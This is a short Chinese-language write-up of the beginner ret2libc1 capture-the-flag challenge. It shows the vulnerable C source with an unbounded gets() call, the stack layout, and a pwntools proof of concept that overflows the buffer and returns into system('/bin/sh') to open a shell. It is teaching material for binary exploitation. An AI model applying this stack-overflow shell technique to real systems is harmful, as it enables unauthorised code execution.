# 漏洞分析报告: ret2libc1

## 基本信息

| 属性 | 值 |
|------|-----|
| 文件名 | ret2libc1 |
| 架构 | i386 (32-bit) |
| 漏洞类型 | ret2libc Stage 1 |

## 漏洞详情

### 源代码
```c
char *shell = "/bin/sh";  // 全局字符串

int main(void) {
    char buf1[100];
    printf("RET2LIBC >_<\n");
    gets(buf1);  // ← 漏洞点
    return 0;
}
```

### 利用分析
- 程序包含 `system@plt` 和 `/bin/sh` 字符串
- 所有地址已知, 最简单的ret2libc

### 栈布局
```
[padding 112B][system_plt][fake_ret][binsh_addr]
```

## PoC
```python
from pwn import *
p = process('./ret2libc1')
payload = flat(['A'*112, 0x08048460, 0xdeadbeef, 0x08048720])
p.sendline(payload)
p.interactive()
```

## 难度: 初级
